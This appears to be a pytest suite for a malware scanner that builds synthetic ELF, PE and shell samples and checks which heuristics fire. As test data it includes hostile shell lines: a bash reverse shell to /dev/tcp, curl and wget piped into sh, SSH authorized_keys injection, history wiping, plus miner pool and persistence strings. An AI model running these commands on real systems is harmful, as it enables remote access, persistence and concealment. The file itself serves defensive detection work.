"""ELF, shell and PE analysis on synthetic samples."""
import os

import pytest

from test_detect_samples import (build_elf, build_elf_no_sections, build_pe,  # noqa: F401
                                 home)

from waregone.scanner import Scanner

pytest.importorskip("elftools")
pytest.importorskip("pefile")


def scan(tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data) if isinstance(data, bytes) else p.write_text(data)
    return Scanner(clamav=False).scan_file(p)


def reasons(f):
    return " | ".join(f.reasons)


# --- ELF ---------------------------------------------------------------------------------

def test_plain_elf_is_clean(home, tmp_path):
    f = scan(tmp_path, "tool", build_elf(b"hello world", [(".text", b"\x90" * 100)]))
    assert f.verdict == "clean" and f.details["kind"] == "elf"


def test_elf_upx_marker(home, tmp_path):
    f = scan(tmp_path, "packed", build_elf_no_sections(b"UPX!" + b"\x01" * 50))
    assert "Packed with UPX (ELF)" in f.reasons
    assert any("no section headers" in r for r in f.reasons)


def test_elf_high_entropy_section(home, tmp_path):
    f = scan(tmp_path, "enc", build_elf(b"", [(".blob", os.urandom(20000))]))
    assert any("High-entropy ELF section .blob" in r for r in f.reasons)


def test_elf_static_stripped(home, tmp_path):
    f = scan(tmp_path, "s", build_elf(b"", [(".text", b"\x90" * 100)]))
    assert f.details.get("static_stripped") is True and "Statically linked and stripped" in f.reasons
    f2 = scan(tmp_path, "s2", build_elf(b"", [(".text", b"\x90" * 100)], symtab=True))
    assert not f2.details.get("static_stripped")


def test_elf_miner_and_preload_strings(home, tmp_path):
    payload = b"connect to stratum+tcp://pool.example:3333 and write /etc/ld.so.preload"
    f = scan(tmp_path, "m", build_elf(payload, [(".text", b"x" * 10)]))
    assert f.verdict == "malicious"
    assert "Cryptominer pool URL (stratum)" in f.reasons


def test_elf_persistence_and_authkeys(home, tmp_path):
    payload = b"/etc/cron.d/x /etc/systemd/system/a.service systemctl enable a /root/.ssh/authorized_keys"
    f = scan(tmp_path, "p", build_elf(payload, [(".text", b"x" * 10)], dynsyms=[]))
    assert any("Persistence paths" in r for r in f.reasons)
    assert any("authorized_keys" in r for r in f.reasons)


def test_elf_ptrace_antidebug(home, tmp_path):
    f = scan(tmp_path, "d", build_elf(b"TracerPid", [(".text", b"x" * 10)], dynsyms=[("ptrace", False)]))
    assert any("Anti-debug" in r for r in f.reasons)


def test_elf_ld_preload_hook_library(home, tmp_path):
    syms = [("dlsym", False), ("readdir", True), ("fopen", True)]
    f = scan(tmp_path, "hook.so", build_elf(b"", [(".text", b"x" * 10)], dynsyms=syms, etype=3))
    assert any("LD_PRELOAD hook library" in r for r in f.reasons)


def test_elf_reverse_shell_imports_and_dev_tcp(home, tmp_path):
    syms = [(n, False) for n in ("socket", "connect", "dup2", "execve")]
    f = scan(tmp_path, "rs", build_elf(b"/dev/tcp/10.0.0.1/4444", [(".text", b"x" * 10)], dynsyms=syms))
    assert any("Reverse shell pattern" in r for r in f.reasons)
    assert any("/dev/tcp/" in r for r in f.reasons)
    assert f.verdict == "malicious"


def test_truncated_elf_does_not_crash(home, tmp_path):
    f = scan(tmp_path, "t", build_elf(b"", [(".text", b"x" * 100)])[:90])
    assert f.verdict in ("clean", "suspicious") and "Malformed ELF" in f.reasons


# --- shell heuristics --------------------------------------------------------------------

@pytest.mark.parametrize("line,needle", [
    ("curl -s http://x.example/i.sh | sh", "curl|sh"),
    ("wget -qO- http://x.example/i | sudo bash", "curl|sh"),
    ("chmod +x /tmp/.x && /tmp/.x", "/tmp"),
    ("history -c; unset HISTFILE", "history"),
    ("echo 'ssh-rsa AAAA' >> ~/.ssh/authorized_keys", "authorized_keys"),
    ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "Reverse shell"),
])
def test_shell_patterns(home, tmp_path, line, needle):
    f = scan(tmp_path, "x.sh", "#!/bin/sh\n" + line + "\n")
    assert needle.lower() in reasons(f).lower(), reasons(f)
    assert f.score >= 25


def test_shell_dropper_combo_is_malicious(home, tmp_path):
    f = scan(tmp_path, "i.sh", "curl http://x.example/a | sh\nchmod +x /tmp/a\nhistory -c\n")
    assert f.verdict == "malicious"


def test_shell_patterns_in_python_source_are_reduced(home, tmp_path):
    f = scan(tmp_path, "t.py", "x = 'curl http://x | sh'\ny = 'history -c'\nz='>> authorized_keys'\n")
    assert f.verdict == "clean"


# --- PE ----------------------------------------------------------------------------------

def test_pe_imphash_and_authenticode_details(home, tmp_path):
    pe = build_pe(imports={"kernel32.dll": ["ExitProcess", "VirtualAllocEx", "WriteProcessMemory"]},
                  tls_callback=True)
    f = scan(tmp_path, "a.exe", pe)
    assert len(f.details["imphash"]) == 32
    assert f.details["authenticode"] == "absent"
    assert any(r.startswith("PE imphash: ") for r in f.reasons)  # shown when flagged
    assert f.details["import_count"] == 3


def test_pe_authenticode_present(home, tmp_path):
    f = scan(tmp_path, "s.exe", build_pe(security=b"\x30" * 64))
    assert f.details["authenticode"] == "present (not verified)"


def test_pe_wx_section_and_odd_names(home, tmp_path):
    f = scan(tmp_path, "w.exe", build_pe([(".text", 0x60000020, b"\x90" * 300), ("zzq", 0xE0000020, b"\x90" * 300)]))
    r = reasons(f)
    assert "Section zzq is writable and executable" in r
    assert "Non-standard section names: zzq" in r


def test_pe_high_entropy_overlay_and_embedded_pe(home, tmp_path):
    inner = build_pe()
    f = scan(tmp_path, "o.exe", build_pe(overlay=os.urandom(20000)))
    assert any("High-entropy overlay" in r for r in f.reasons)
    f = scan(tmp_path, "e.exe", build_pe(overlay=b"junk" * 10 + inner))
    assert any("Embedded PE file in overlay" in r for r in f.reasons)


def test_pe_embedded_pe_in_resources(home, tmp_path):
    f = scan(tmp_path, "r.exe", build_pe(resource_blob=build_pe()))
    assert "Embedded PE file in resources" in f.reasons
    f = scan(tmp_path, "r2.exe", build_pe(resource_blob=b"plain data" * 20))
    assert "Embedded PE file in resources" not in f.reasons


def test_pe_tls_callbacks(home, tmp_path):
    f = scan(tmp_path, "t.exe", build_pe(tls_callback=True))
    assert any("TLS callbacks" in r for r in f.reasons)
    assert not any("TLS" in r for r in scan(tmp_path, "n.exe", build_pe()).reasons)


def test_pe_few_imports_high_entropy(home, tmp_path):
    f = scan(tmp_path, "p.exe", build_pe([(".text", 0x60000020, os.urandom(4000))],
                                          imports={"kernel32.dll": ["ExitProcess"]}))
    assert any("Very few imports" in r for r in f.reasons)
    # normal code (low entropy) with few imports is not flagged
    g = scan(tmp_path, "q.exe", build_pe(imports={"kernel32.dll": ["ExitProcess"]}))
    assert not any("Very few imports" in r for r in g.reasons)


def test_malformed_pe_does_not_crash(home, tmp_path):
    f = scan(tmp_path, "bad.exe", b"MZ" + os.urandom(200))
    assert "Malformed PE header" in f.reasons
